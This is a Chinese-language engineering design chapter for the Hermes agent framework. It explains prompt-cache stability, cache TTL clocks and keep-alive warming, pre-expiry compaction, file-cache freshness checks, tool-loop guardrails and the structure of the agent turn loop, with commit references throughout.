进程启动环境里已有的值被标记为 launch-supplied（启动时供给），`/reload` 删除 .env 行时不能丢掉它们——但归属判定的两个漏洞都修了（commit id: 3a717735eb、f60f72d4fc、bc94ba96bc、b2b05177ce）。其一，`hermes --tui` 的网关子进程启动时 .env 已全部在环境里，启动快照把它们全记成 launch-supplied，删除行失效；现在凡被 dotenv 加载过的名字一律归 .env 所有（`hermes_cli/env_loader.py:49` 的 `_LOADED_DOTENV_KEYS`）。其二，启动后在同一值下被写进 .env 的键持续命中 launch-supplied，删除行同样失效；现在写入 .env 即把键的归属移交过去（`:515` 的 `disown_launch_value`、`:524`、`:531` 的优先判定）。显式 `--api-key` 在每回合的 .env 刷新中保持优先。

### 文件缓存的新鲜度判据

**拿文件属性当新鲜度判据，有个绕不开的死角。** 缓存要不要重读一个文件，最省事的判据是 stat 签名（大小、修改时间这类文件属性）：签名没变就沿用上次的结果。但同尺寸的原地改写若落在同一个粗粒度时间戳刻度内，mtime、ctime、大小、inode 全都不变——轮换过的 api_key、改过的端口就这样被旧解析结果顶住，进程活着多久旧值就用多久。现在的判据是"后端版本 + 内容摘要"（commit id: 5f02a8）：摘要只在 mtime 落进可疑窗口（约两秒，与变更监视器共用的"疑似刚写完"判定，`utils.py:57`）内才补算，文件已稳定时不多花一次读取；这套判据覆盖所有可能装着密钥、令牌、配对名单、路由或配置的文件缓存（commit id: 76f2fd），auth 存储、已批准用户、webhook 路由密钥、MCP OAuth（开放授权协议）令牌文件、技能提示词清单等几十处换用同一个辅助函数——旧判据会放过"换钥匙"，新判据用一次便宜的内容读取保底。边界有三处：冻结配置快照的 worker 不为算摘要打开 config.yaml——worker 里不许碰档案文件，"最近写过"的判定取 mtime 与 ctime 中较晚者，因为 `cp -p` 一类操作会恢复旧 mtime 而 ctime 不会（commit id: 6f37cc）；stat 成功却读不了的文件（权限 000、stat 与取哈希之间被删），摘要退化为一个错误名、必定不命中，让调用方自己的读取路径按原有恢复逻辑处理错误，而不是在算缓存键这一步就抛异常（commit id: 82d5c0）；签名要存起来、留到以后某个时刻或下个进程再比对的场景，一律总是算摘要——可疑窗口里存下的空摘要会在下次比对时被误判成"文件变了"，白白多算一次（commit id: f09d03）。

系统提示里技能索引每行的描述宽度是配置项（commit id: 1bcad4、ee57e22d18、6cec6842a9）：`skills.index_desc_limit` 由 profile 读取，钳制在 60 到 1,024 之间（1,024 是 frontmatter 描述的硬上限），`skill_manage` 的校验上限同步跟随（`agent/skill_utils.py:846` 的默认值与上限、`:853` 的 `get_skill_desc_limit`、`:873` 的按词边界裁剪）。扩散面很宽：环境变量 `HERMES_SKILLS_INDEX_DESC_LIMIT` 删除，磁盘快照与进程内 LRU 的键都带上该宽度（`agent/prompt_builder.py:1134`、`:1456`），`/learn`、curator 提示与 `skill_manage` 的动态 schema 引用同一个函数，未配置时保留静态 schema 字节不变——配置不变则请求前缀逐字节不变，缓存照旧命中。非法输入的路径也修了：此前用 `str.isdigit()` 预判，它会接受 `²` 这类上标字符，而 `int()` 又拒绝超长数字串；现在直接 `int()`、失败时退回 60。

缓存路由的学习表有两处边界修正（commit id: ed9b42、83b889e7d4）：目录把"不收费"或"自动缓存"记为 `"0.0000000000"`、`0` 或 `0.0`，把它们当成有价格的缓存写进表会给这些路由发送缓存标记；现在只接受正的有限数值，解析失败按"无价格"处理（`agent/prompt_caching.py:258` 的 `catalog_cache_markers`）。样本裁剪的规则（`agent/prompt_cache_routes.py:113` 的 `_push`）：列表只保留最近 8 个样本，满时优先删掉"同一会话里还有别的样本"的最旧一条——旧实现允许单个会话连续 8 次未命中就把另一个会话唯一的样本挤掉，"需要两个不同会话一致"的规则会凭空消失。`warming_rule`（`:216`）一次读取同时取出显式与非显式两条路由记录，未标记请求在两条缓存都从不读回时按 `no-cache` 处理。这张表由实际用量统计推断路由的真实缓存行为（不回读、命中仍重写、寿命短于档位），惯性是刻意的：路由行为变了，也要新的跨会话证据才能翻转结论。

网关命令目录的刷新改走 stale-while-revalidate（先返回稍旧的缓存数据、同时后台刷新，刷新完成前客户端拿到的是即时但可能略旧的目录）。`commands.catalog`（技能与命令清单的投影）此前每次刷新都同步扫描，空闲 CPU 成本高；现在已构建过的 scope 先返回缓存投影、同时在池 lane 上起后台线程刷新，目录刷新保持有序、技能门控状态保持实时（`tui_gateway/command_discovery.py:507` 的后台刷新、`:526` 的服务语义）。配套地，skills 变更监视器引入占空比守卫：签名探测按事件类型指数退避（空闲时退到分钟级），成本冷却只计入树遍历，技能签名按根路径记键并对照已发布基线做差量（`tui_gateway/change_watcher.py:947`；commit id: b377cb13d2、166ed133e1 等）。

## 主轴：提示词缓存神圣

```mermaid
flowchart TD
    subgraph STABLE["进入请求前缀、必须跨请求稳定"]
        A["系统提示词与工具清单"]
        B["技能索引<br/>描述宽度、条目顺序固定"]
        C["历史消息<br/>只追加、不改写"]
    end
    subgraph VOLATILE["允许变化，但要放在末尾或压进历史"]
        D["当前时间、环境提醒"]
        E["goal 提醒"]
        F["压缩摘要<br/>在压缩点替换原文"]
    end
    STABLE --> REQ["模型请求"]
    VOLATILE --> REQ
    REQ --> CACHE["缓存命中<br/>只计算新增部分"]
    X["任何一处前缀变化"] -.->|"从变化点起全部重新计算"| REQ
```

这一章的主轴是一条经济约束：跟 AI 长对话时，每次请求都带着前面几万字；语言模型推理的大头成本在 prefill（每轮把输入从头读一遍），服务商把"和之前请求完全一致的开头"缓存起来，命中部分只按正常价格的一小部分计费。对话越接越长，这个开头越值钱：到第 50 轮，真正要重算的只有最新增量，前面几万字全走缓存。代价是**开头一个字都不能变**，变了缓存作废，整段历史要重新计算、按正常价格计费：

```mermaid
flowchart LR
    REQ["第 50 轮的请求"] --> A["第 1-49 轮的历史（逐字节不变）"]
    A -->|"缓存命中：复用上次的计算结果，费用低"| BILL["实际成本"]
    REQ --> B["本轮新增量"]
    B -->|"重新计算，按正常价格计费"| BILL
    ALT["中途任何一处改动（改提示词 / 换工具清单 / 重写历史）"] -.->|"缓存全失效，整段历史重新计算、按正常价格计费"| BILL
```

Hermes 把"会话期间提示词逐字节稳定"当成最高不变量：不改历史消息、不换工具清单、不重载记忆。所有中途必须注入的内容（斜杠命令展开的技能正文、子目录说明、各种运行时提醒）一律搭在工具结果或 user 消息上，绝不碰系统提示词。能推迟的变更默认下次会话才生效，急用的给 `--now` 参数显式打开。

这个不变量派生出贯穿全项目的一串设计，每一条在对应章节展开：

- **对话进行中绝不改动已有上下文**（Agent 循环的两条硬性消息不变量之一）；
- **工具清单在多通道之间字节级固定**（pin 机制，见"工具系统"）；
- **记忆是冻结快照加实时副本的双状态**——写入立即写磁盘，提示词纹丝不动（见"记忆系统：学习循环"，那里算了一处缓存经济账）；
- **会话中途生效的技能经一次性增量提示到达模型**，而不是重建提示词索引（见"记忆系统：学习循环"）；
- **用户明确指定的模型 ID 原样保留**，模糊纠正是被真实事故否决的（见"模型接入"）；
- **压缩是唯一的例外**——不压缩就超窗，两害相权取其轻（见"Agent 循环"）。

给这个不变量算一处账就知道它为什么排第一：如果每写一条记忆就刷新系统提示词，缓存从第一个字节起全部失效，整个会话要重新读一遍、按正常价格计费——省下的只是 2200 字符的容量管理，扔掉的是几万 token 的缓存，一次写入的隐性账单比整轮对话的增量成本还高。所有便利功能都要先过这道审查：你注入的每个字符，用户都在用真金白银付它的缓存失效。

### 系统提示词的显式刷新通道

"推迟到下次会话生效"是默认规则，但它留了一个死角：继续中的会话每个回合逐字节重放存量系统提示词——网关每次从会话行恢复，热的缓存 agent 留在内存里——所以 SOUL.md 的修改、新增或改动的技能、项目上下文的变化，只能等 `/new` 才到达，而 `/new` 连历史一起扔掉；推送了 profile 更新并重启网关的操作者，没有任何办法让存量会话采用新提示词。显式的例外通道是 `hermes sessions refresh-prompts`（可指定会话、可 `--json`）（commit id: e240d6）：它在档案的 state.db 里记一个刷新代数（一个计数器统一排序全档案与单会话的请求）；继续中的会话在下一回合开始时对比这个代数与会话 model_config 里盖的章，存量提示词更旧就照 Bot Chat 能力刷新的先例重建——先恢复 tools[] pin，清掉技能提示词缓存与快照，经 `_build_system_prompt` 重建（重载记忆、重渲染插件段落，与压缩边界同一套动作），缓存断点记为既有的 `system_prompt_rebuild` 原因，`on_session_start` 不触发，新字节与新代数持久化、之后的回合照旧逐字节恢复，一次请求只断一次缓存。

热的 agent（网关 agent 缓存、TUI（终端界面）、桌面端）从 build_turn_context 做同一个检查，网关运行中也能刷新。没记录请求时存量提示词逐字节复用，继续中的每回合只多一次 state_meta 点读——没有文件扫描、没有配置键、没有监视器、没有回合中途的改动。tools[] pin 刻意保留：这次刷新只管指令，工具清单的变化本来就在压缩边界到达长会话。刷新是显式例外，代价是记录在案的一次缓存断点。

### 批量委托的预热门

同一批次的 subagent 发送同一份 tools[] 与系统提示词骨架，只有目标不同——同时开始，每个孩子的首次请求都会错过服务商缓存、整段前缀按原价计算；而服务商的缓存条目在写入方的响应开始流式输出时就可读。`delegation.prefix_stagger_seconds`（opt-in，默认关闭）就是为这个问题准备的可选门（commit id: 6d0686、fbec17e9e2、494b618eb9）：批里第一个孩子（leader）照常先执行，同路由的兄弟被扣住（路由键的定义由各后端自己声明，commit id: 494b61），等到 leader 的首个响应开始流式输出、leader 执行完毕、或到达上限——三者取先（`tools/delegate_tool_prefix_gate.py:1-9` 的模块注释）；只有 Hermes 标记了提示词缓存的路由参与等待，其余路由等待纯属延迟（`:23` 附近的 `_caches_prompts` 判定）。等待在缓存可读那一刻就消失，代价是一份首 token 时间、固定的每孩子睡眠。父会话停止时后台的兄弟继续活完（commit id: fbec17），被门跳过的孩子正常释放。

委派的路由判定与这个开关分了家（commit id: c51821、5b4f4f04eb9、b355fa3af4e）：网关按聊天启动策略把 `daybreak_surface` 记到每一回合的 agent 上（网关自托管的聊天即属主聊天、直接放行），后台任务继承同一判定；查询函数返回三态——`False` 是判定拒绝，`None` 是尚未判定（`agent/session_source.py:50-57`，`gateway/run_config_loaders.py:283`、`:302`）。"这个回合能不能走 Daybreak"有记录可查，与 `agent.daybreak` 总开关各管各的。

### 缓存时钟：窗口状态的唯一出处

缓存到底还热不热，只有零散的信号可看——专门的时钟负责给出唯一应答（commit id: 4a89bc）：`agent/prompt_cache_clock.py` 在每次请求后记录线上真实发生的缓存层级——每个成功尝试记录服务商响应所证明的层级（`normalize_usage` 保留 `cache_write_by_ttl`），`cache_window()`（`agent/prompt_cache_clock.py:548`）回答"现在还热吗"；路由按 provider、规范化 base_url、model 三元组区分，各走各的窗口；`ProviderProfile.prompt_cache_max_ttl` 把服务商的缓存天花板写成数据（Nous Portal 的上游七分钟后丢 1h，档案里就写 `5m`，`agent/prompt_caching.py:207` 的注释说明了缘由）。窗口状态持久化为 `sessions.prompt_cache_clock`（一段 JSON，走既有的 token batch 写入，`hermes_state_usage.py:314`），恢复的会话带着上次的状态接着算。`/context` 的显示相应分四档：warm until / may still be warm until / expired / unknown。

"过期时间 = 最后触碰 + 层级"这个基础模型有六处修正（commit id: 58886f、453d6b9fb2、270d6dfd08、4162ecf11f、e612fbedc6、08e08386f9）。对 OpenAI GPT-5.6+ 它不成立——一次读取把覆盖刷新到至少其后的 30 分钟、12h 的写入期限不因读取重启，于是窗口带 `guaranteed_until` 与 `estimated_until` 两个终点、每层有各服务商的刷新规则；原地归档（剪枝、微压缩）不动压缩计数，时钟改把自己的本地改写计数记入见证；worker 读代数改走属主在 usage 回执里盖的章，避免一次必须写日志的读取；时钟的存储读取全部尽力而为，失败报 unknown，一次成功的应答不再因此弄丢；档案天花板改为 keyword-only 参数，插件子类的位置参数槽不被挤动；恢复时的"假定窗口"回退只给计数器显示确实读写过缓存的会话——一条只失败过的 OpenRouter 检测会话不会凭错误行恢复出一个 1h 窗口。

### 生命周期控制器：保温与过期前的统一决策

缓存的保温与过期由一个生命周期控制器统一管（commit id: 16099a）：`agent/prompt_cache_lifecycle.py` 拥有每个过期前决策点的决定，替代旧保温器的调度器与旧过期压缩的判定（`agent/prompt_cache_warmer.py` 与 `agent/cache_expiry_compaction.py` 两个文件删除）。规则按会话的性质分家：一次真实请求打开 3 次 keep-alive 的额度；人打字的聊天（CLI、TUI、桌面端、消息平台）空闲时继续保温，机器节奏的会话（subagent、side agent、fork、自动化来源）只在工具运行时保温。额度用尽且窗口保证在 30 分钟以上、上下文过压缩阈值的一半、自上次压缩又有增长的，由界面属主认领一次过期前压缩；压缩完成后 CLI 与 TUI 再为这个聊天预热一份新额度。任何一次 keep-alive 落空，这个会话的保温就此结束。

1,200 行的控制器按主题拆成四个模块（commit id: 58d694）：replay（哪些请求重放、输出上限、走哪个客户端）、economics（一次 keep-alive 的成本对它避免的重写）、edge（缓存边界认领的各道闸）、warmer（保温器与面向 agent 的对接面），`__init__` 只做统一的导出入口。配套的经济口径：1h 缓存写按 2 倍输入计价（commit id: 729da0，定价表原本只带 5m 档的 1.25 倍写价；响应自己声明 1h 写 token、或时钟判定该路由尊重所发的 1h 档时按 2 倍计）；keep-alive 按响应实际服务的档计价（commit id: ab5b40）；Nous 模型在目录给出缓存写价时才发缓存标记、1h 写按目录价计（commit id: 8116fa）；Nous Portal 声明 1h、接入完整生命周期（commit id: bf6a59）。

### 缓存档位默认值

`prompt_caching.cache_ttl` 默认 `auto`，跟着会话性质走（commit id: 8ef538）——人打字的会话默认请求 Anthropic 的 1h 缓存档，机器节奏的保持 5m。auto 按会话来源分派：一次性任务、后台任务与自动化来源保持 5m（commit id: 68c9cd）；side agent 保持 5m（commit id: 79eaa2）；后台审查与 `/btw` fork 不继承 1h 档（commit id: fd55a0）；档位在平台盖章与请求时各自重解析（commit id: 8cb040）；auto 保留来源档、每次发送按模型钳制（commit id: 2828b8）。配置迁移只清掉模板种子出的 `cache_ttl: "5m"`——迁移号定为 v54，且只动 `prompt_caching` 节自己的模板行、用户的显式设置一个不碰（commit id: 1a2c40、d47cc0c112、447f272289、d1a322fa84）。

### keep-alive 保温

工具轮活得比缓存寿命久时，保温常开（commit id: d83861 引入时是 opt-in、commit id: d8315d 起常开并删掉 idle 模式与配置旋钮）：在寿命走到 90% 时以 `max_tokens=1` 重放最后一次请求，一次缓存读（约为它避免的那次缓存写的十二分之一）保住整个前缀；Anthropic Messages 与 Chat Completions 网关两条线路都保温，经济闸拒绝便宜、未定价、订阅已含的路由。

keep-alive 自身的纪律约束着每个环节：重放绑定到它重放的那份前缀、取消之后不再补发、重置 epoch 给总额上围栏（commit id: d423fa）；keep-alive 触发辅助调用事件、缓存价未知就不保温、在重置锁下计总额（commit id: 8b2773）；未缓存的尾部也要计价、用量记在发出它的会话（commit id: f13b4e）；miss 即停止保温、上限只计真正计了费的刷新（commit id: 6897eb）；每次回合退出都停保温、不为 fork 保温、绕过 OpenRouter 的响应缓存（commit id: 5baa52）；计时从请求发出起算、所有权检查原子（commit id: 9b0dbe）；重试请求从自己的发送时刻保温（commit id: f1be06）；GPT-5 与 o 系预留 keep-alive 实际会发的输出上限 16（commit id: 961080）；keep-alive 的记录经 agent 自己的存储句柄写入（commit id: 06f48b）。重放的选路排除会把 effort 折算成 thinking 额度的 Claude 模型（commit id: cd7bbf）——重放出的请求参数与原请求对不上，保温反而重写缓存。

### 过期前压缩与裁剪归档

过期前压缩接进同一套账：1h 窗口保证热的空闲人聊会话，在窗口的 90%（54 分钟）且上下文达到 10 万 token 时压缩（commit id: 100dd2）——用户回来面对的是一份小的压缩后上下文，按冷缓存整段重写一次。5m 窗口从不触发、机器会话从不触发、回合进行中从不触发，走手动压缩的 pipeline（`trigger=cache_expiry`，冷却与熔断照常生效）。压缩的摘要调用借对话的暖前缀（commit id: 4adb21），专用路线已删除、过期前压缩走正常压缩模型（commit id: 91005c）；每个窗口只触发一次、到点才触发（commit id: d23dc1）。压缩裁掉的工具结果逐字节归档进 `cache/pruned/`、摘要器读的存根指名文件（commit id: ae77de，沙箱后端保留普通存根、不写盘）。归档的完整形态（commit id: 8e8b58 起 7处）：被裁结果与其前一次工具调用一一对应，流式引用的读取也登记在案；归档引用的读取没有两万行的上限；读回指向某个归档时重新打开那个归档；热加载的裁剪下限被钳制并报出真实的"无事可做"原因；失败的独占归档文件会被清理；存根保留模型后续需要的细节；沙箱后端把裁剪结果归档到沙箱自己可读的路径。到期扫描随后不再搭家庭作业的便车（commit id: c5913fe331）：keep-alive 用完的聊天，压缩本该在下一条 keep-alive 本该发出的时刻触发（5 分钟缓存条目结束前约 50 秒），但网关只在 300 秒一轮的家庭作业里找到期会话，通常在缓存已死几分钟之后才动手——提交说明里的实例：一个 481K 的会话 05:43 结束 keep-alive、约 05:48 缓存过期、05:51 才压缩，间隙里来一条消息就要按冷缓存付整份旧提示词。现在到期扫描有自己的观察器，按属主们的 30 秒节奏跑（`gateway/run_watchers.py:150` 起的 `_compact_idle_sessions_before_cache_expiry`，每个会话一个后台任务、并发有上限、摘要可能跑几分钟所以绝不串行等它），摘要在最后一条 keep-alive 还盖着缓存条目时就开始；摘要中途来的消息本来就在认领门上等待，从压缩后的历史发出。配套一处：回合外的压缩（缓存边缘、空闲、消息里的 /compress）提交时向会话查看者发布一份部分的 session.usage 帧——压缩后尺寸（按会话自己的系统提示词与工具估算，用一次性压缩 agent 的默认工具集）、缓存冷态与递增的压缩计数（`agent/turn_context.py:443` 附近），不然连着的 CLI、TUI、桌面端的上下文进度条会一直显示旧尺寸到下一次回复。

### 跨会话学习每条路由的缓存行为

Hermes 跨会话学习每条路由真实的缓存行为（commit id: 579e25）：`agent/prompt_cache_routes.py` 维护每 profile 一份 `<HERMES_HOME>/cache/prompt_cache_routes.json`（原子写、至多 500 条、7 天过期），按提供方、主机、模型与标记使用记键，由缓存时钟从每个已收到的响应喂养——正常回复与 keep-alive 都算、不发检测请求；两份一致样本之后给出裁定：从不读回的路由不发 keep-alive 也不发标记、每次命中都重写前缀的路由不发 keep-alive、早期落空的路由按学到的寿命保温（不超过档位上限，一分钟以内就不保）。受管本地模型的卸载计时从它的回复完成那一刻起算（commit id: 0e8e42）。

**回合结束的报告与暂停回复有一套独立的账。** 每个回合结束时 `message.complete` 先到，之后才是回合工作线程在释放会话、完成 Git 与工作区检测之后发出的 `session.info running=false`，而桌面可能先收到下一回合的 `message.start`；因此 `message.complete` 标记"该回合的报告尚未支付"，下一条 `running=false` 支付它，较新的回合已经活动时这份报告只描述已完成的回合、不再结算当前回合（commit id: a92559）。每次完成各自欠一份报告，`turnEndReportsOwed` 数组逐条支付，30 秒内无人支付的标记失效（commit id: 8edf21）；迟到的报告不结束下一回合的压缩阶段（commit id: f63784）。暂停回复是另一条线（commit id: b26170）：因工具运行被暂停、随后用隐藏提示继续的同一条回复不显示"Response stopped"——存储历史里被停止的气泡后面跟着隐藏用户行与更多助手输出时丢掉停止标记，可见用户行或系统行仍保留；实时路径上 `message.start` 发现最后可见行是被停止的回复时设置 `ChatMessage.continued`，只影响显示，`interrupted` 仍保留供回执记录。暂停通过 `session.interrupt` 的 `resume: true` 表达，`message.complete` 带 `paused: true`，桌面用 `store/paused-replies.ts` 保持暂停态直到继续回合完成、或 120 秒内既没开始也没完成。暂停的保持覆盖队列面板按钮与压缩会话（commit id: 3285ac），其他表面经 `requestComposerSubmit` 发来的请求在暂停期间进入本地队列、等继续回合完成后再发（commit id: 6d50ab），会产生提示的斜杠命令同样排队、命令本身立即执行（commit id: 0fc29d）。边界写在实现里：暂停状态按窗口保存，网关拥有的会话拒绝 `resume` 并返回 4001；报告本身不携带回合 id，30 秒窗口内仍有归属歧义。

原生回放的两份记录要对得上（commit id: 62c35b）：`prune_native_tool_blocks` 在去重与 `delegate_task` 并发上限丢弃调用之后，从 `anthropic_content_blocks`、`bedrock_content_blocks` 里只删除属于被丢弃调用的 `tool_use` 块，保留 thinking/text、签名、块顺序以及无法归属的块（`agent/tool_call_batches.py:74`）；调用点在 id 规范化之前，sidecar 里的 id 仍能匹配。侧车先于 `tool_calls` 回放时，被丢弃的调用没有对应 `toolResult`，Bedrock Converse 会整轮拒绝并让所有回退模型一起失败。修复只覆盖守卫确实减少了调用数的情况；命名非法但仍留在 `tool_calls` 里的调用，它的块必须保留。

终端类工具结果的预览是"头部、省略标记、尾部"三段（commit id: 5b397e）：带退出码的结果，失败时构建的错误行通常在尾部，只给头部预览就得再调 `read_file` 才能看错误；`_pageable_text` 返回 `lead`、`text`、`trail` 三段（`tools/tool_result_storage.py:562`），预览只从正文取尾部，写入 spill 文件的拼接结果保持逐字节一致，spill 文件仍保存完整输出（`:646` 的 `_head_tail_preview`）。保存失败时省略标记只报被省略的字符数，不声称"完整输出在 spill 文件里"（commit id: 26264a）。头部额度让给尾部会减少上下文开头的信息量，这是有意的交换。

## Agent 循环

回合循环本身并不神秘。`agent/conversation_loop.py` 里是一个同步的 while 循环：把对话历史和工具清单发给模型，模型要么回话（回合结束），要么发起工具调用；调用工具，把结果追加进消息列表，再来一轮。`agent.max_turns` 默认不设上限——配置注释写明上限曾造成任务中途静默截断，要封顶就给正整数（`hermes_cli/config_defaults.py:64-66`，`run_agent.py:241`）；循环带 budget（额度）追踪和随时可打断的检查。工程含量在循环外围：

```mermaid
flowchart TD
    IN["用户消息（执行中途的 /steer 插话插入位置：<br/>独立 user 消息插在最新工具结果之后，不涂到已保存的工具消息上）"] --> CTX{"会话占用超阈值？"}
    CTX -->|"网关层超 85% / agent 层超 50%（可按模型覆盖）"| COMP["压缩（唯一被允许改历史的操作）<br/>三步：直接裁老旧工具输出 → 挑压缩边界 → 辅助模型生成结构化摘要"]
    COMP --> ASM
    CTX -->|"未超"| ASM["组装请求：对话历史 + 工具清单（toolsets.py 核心名单全量发送）"]
    ASM --> LLM["发起模型调用"]
    LLM --> EMPTY{"空响应？"}
    EMPTY -->|"是"| LADDER["恢复梯子：先重试 → 补一条提醒 → 换续写方式<br/>每级守住角色严格交替"]
    LADDER --> LLM
    EMPTY -->|"否"| TOOL{"带工具调用？"}
    TOOL -->|"是"| RUN["执行工具（local / Docker / SSH / Singularity / Modal / Daytona / Vercel Sandbox 七种终端环境之一）"]
    RUN --> APP["结果追加进消息列表<br/>两条硬性不变量：不改已有上下文、角色严格交替"]
    APP --> CTX
    TOOL -->|"否（纯回复）"| FIN["回合结束"]
```

**每个阶段一个文件。** 请求前检查、发起 API 调用、处理错误、接住响应、执行工具、处理超长、恢复重试、生成收尾，各自住在 `agent/turn_*.py` 的一个文件里，改"超长处理"只碰 `turn_overflow.py`。回合阶段需要一整个命名系列来管理，这本身就说明生产级 agent 循环的主体不是循环，而是失败处理。循环外围有两类失败处理。

模型返回空响应时，有一条逐级升级的恢复梯子（先重试，再补一条提醒，再换续写方式），每级都守住"角色严格交替"的底线。提醒只补在当次请求发出的副本上（`agent/turn_empty_response.py:47` 的 `add_empty_response_retry_hint`，thinking-only 重试垫输入侧的补全提醒、见 `:255-260` 的注释），存储的历史与更早的缓存前缀一个字节不动——主轴的不变量在失败处理路径上也守住了。这条纪律的由来（commit id: 8edd31）：推理模型只产出思考内容时，恢复请求曾往历史里垫一行思考前缀——发送前的清洗器会把它剥掉，每次重试与失败的那次字节相同，同一个 reasoning-only 回答一直循环到重试用尽；工具后的提醒还会把合成行埋进活跃历史。

卡流检测器量的是两个数据块之间隔了多久，每来一块就重新计时，所以一个一直在滴数据、却永远不结束的流永远不会被切断——网关一点一点地滴、模型失控地生成，回合就一直卡着。`agent.stream_max_lifetime`（秒，默认 0 即关闭）给整次流式尝试设总时长：来数据块不重置、每次重试重新计时、下限取当前生效的卡流超时（`agent/stream_max_lifetime.py:33-37`、`:66-71`，`hermes_cli/config_defaults.py:260`）；触发后按卡流同样的方式切断（取消尝试、关掉请求级客户端、关 socket）再交给重试或部分交付续写。被上限切断的流只计数、不进跨回合的卡流熔断器——服务商其实一直在回应，否则连着两个长回复被切，下一个健康请求还没发出就会被拒（`agent/chat_completion_stream_monitor.py:234-239`）；同一次尝试被切 3 次仍没退出就放弃这个工作线程（`:22` 的 `_STALE_ABANDON_KILLS`）。文档写明只覆盖 Chat Completions 与 Anthropic Messages 两种流。第一版带的 `HERMES_STREAM_MAX_LIFETIME` 环境变量覆盖在同一批提交里就被删掉——非密钥的行为设置只进 config.yaml（commit id: ac8037、eee418e089、b484be5610、c552db90bc）。

**工具循环的防护线补上了"重复成功"这一类。** 原有的 identical_call_streak 防护要求工具、参数、结果三者字节一致才算重复；带副作用的写操作每次成功都返回新的 ID（发一条评论返回新的 `comment_id`），结果哈希每次都变，防护永远不触发——提交引用的实测里，退化的模型把同一个发评论调用连续重复了约 430 次、零提示（#137170）。现在防护改看"去掉标识符后的结果指纹"：把响应解析成 JSON，递归剥掉 ID、UUID、URL、时间戳这一类标识字段（`agent/tool_guardrails.py:721-744` 的 `_IDENTIFIER_KEYS` 与后缀表），再做规范化哈希。于是重复发评论——只变 `comment_id` 和时间——指纹相同、计入连击；轮询接口的 `status`、`progress` 在推进——指纹变化、连击重置。同一个连击状态的裁决已在所有平台统一成 steer（commit id: 11da2bebc7、7959b8b116、f398febd54、b44fec404d、5f692637c0）：此前超过阈值后拦截相同调用并终结回合、附一句固定的"我停止重试了"，而且只有网关与 cron 这类非交互场景这么办，CLI、TUI、桌面端、ACP、subagent 只告警继续跑，同一个防护在不同入口是两种行为。现在守卫不终结回合，改在工具结果内直接告诉模型这是第几次相同调用、下一步该怎么改，回合继续（`agent/tool_guardrails.py:198` 的 action 枚举、`:268-297` 的各 steer 原因模板、`:692` 的 "Tool loop steer" 标签映射）；被限流挡住的相同失败调用同样拿 steer 提示。豁免清单列得很宽，防止误伤合法的重复：幂等只读工具、无副作用的实时读取、容错的终端与导航工具、可重复的轮询器、浏览器与桌面驱动、参数里 action 是 list/status/get 这类只读动词的调用——滚屏、按键、只读轮询都不算重复制造副作用。护栏提示的追加方式也改了（commit id: 49c1b8）：直接往工具结果上拼字符串会碰到返回图像的调用而抛 `TypeError`，现在按结果的原有形态追加（多模态载荷写进文本部分、内容块列表追加一条文本、字符串才拼接）。

批量 `tool_call` 打包形态（把多个工具调用合并成一条消息的形式）对字符串形态的条目只做一种宽容：两处解析点（打包消息本身与逐条 `arguments`）用 `json.loads(strict=False)` 接受控制字符，与原生路径对齐（`tools/deferral.py:209` 的条目归一、`:229`、`:255`，commit id: 67ee613dc3、f931ce705c）。中间曾有过一段"自动补插入丢失分隔符"的修复管道，两轮评审后整体裁撤——逗号插入分不清"丢了分隔符"与"内层引号未转义"，猜错的修复比失败的解析更难排查；严格合法的输入不进任何修复路径。

**两条硬性消息不变量。** 消息用 OpenAI 格式（role 为 system/user/assistant/tool）。整个项目每改一行都被拿放大镜看两条规矩：一是对话进行中绝不改动已有上下文（主轴已述）；二是角色严格交替，不允许两条同角色消息相邻、不在循环中途塞伪造的 user 消息，因为一些模型服务商对此直接报错。用户在执行中途插话（`/steer`）的插入位置都专门设计过：作为独立的 user 消息插在最新工具结果之后，而不是涂到已保存的工具消息上。

**/steer 的投递做成可追踪、不丢、不重复。** 一轮修复把插话票据化：steer 携带提交票据（`agent/interrupt_control.py:370` 的 `steer(text, ticket=...)`），`withdraw_steer` 能精确撤回那一条；回合结束时 `_settle_turn_end_steer`（`:354`）在同一把锁下原子完成"读用户 Stop、取回剩余 steer、清中断标志"——先到的 Stop 丢弃 steer（有票的保持可撤回），锁内再清信号，避免后来的 Stop 把已交还的 steer 一起清掉。投递点有三条：工具批次结束追加独立 user 行（`agent/agent_runtime_helpers.py:3113` 的 `apply_pending_steer_to_tool_results`——保证角色交替合法且持久化为独立行，避免改写已持久化的工具行导致 provider 提示缓存失配）、发起模型调用前的注入（只在活跃工具结果尾之后追加）、收尾器的剩余交还——由后续表面作为下一轮 prompt 运行，任何一条排空路径上剩余的 steer 都以字面文本投递一次。工具执行期间的重定向降级为 steer（`:383`）并让终端 worker 把前台命令转入后台注册表；Stop 期间不再把 steer 排成新 prompt（commit id: 1e801ff623、34f2ce4cbd 等）。迟到的 /steer 可以在原准入之下、第一条回复还在流式时递归进排队的后续回合——递归前先把第一条回复的开放本地段封存，ACP 的比较拿定案的回答只对它自己的增量，一条流到一半的回复不再被混进下一段的比较（commit id: 781706891e4）。

**一次性运行在结束前等自己的后台结果。** `chat -q`、`-z` 这类一次性运行只跑一个回合，回合结束运行就结束——模型留下 `notify_on_complete` 的后台进程时，它承诺过的"完成后通知我"没有更晚的回合可以到达，结果就此丢失（`agent/turn_finite_completions.py:1-10` 的模块注释）。现在回合到达最终答案而它启动的进程还欠着完成时，这个门拦住回合、等待完成发布（上限是 `terminal.oneshot_completion_wait_seconds` 与剩余运行预算，`agent/turn_finite_completions.py:32-44` 的 `_wait_seconds`——第一个等待固定一个期限，重试不重启额度），完成文本以下一行 user 行追加、回合带着结果继续；模型一直开工新作业又结束回合的，最多等 8 轮仍然结束运行（`:24` 的 `_MAX_ROUNDS`）。交互回合不受影响，它们的完成自己开一个新回合。网关侧配套：one-shot 的结果在进程快速退出与网关队列排空之间存活，pending 的结果在排空中段不被误读为已丢失、恢复时不失去持有（`agent/turn_finite_completions.py` 与网关的结算配合，commit id: 15ae10a913c、4c4dd17cf72、818cc18b4af、9f2e686f5fd）；一次性运行还改为起一个 sessions-only 网关、版本解析离开启动路径（commit id: b2241955ecc）。

**工具清单是每次请求都要发的东西。** `toolsets.py` 维护核心工具名单（终端、读写文件、搜索、浏览器、记忆、技能管理等几十个），每次调模型都全量发给它。核心名单上每多一个名字，每一次 API 调用都多一份开销。这个事实决定了后面很多设计，包括"新能力尽量不进核心"（见"设计原则"的 Footprint Ladder）。

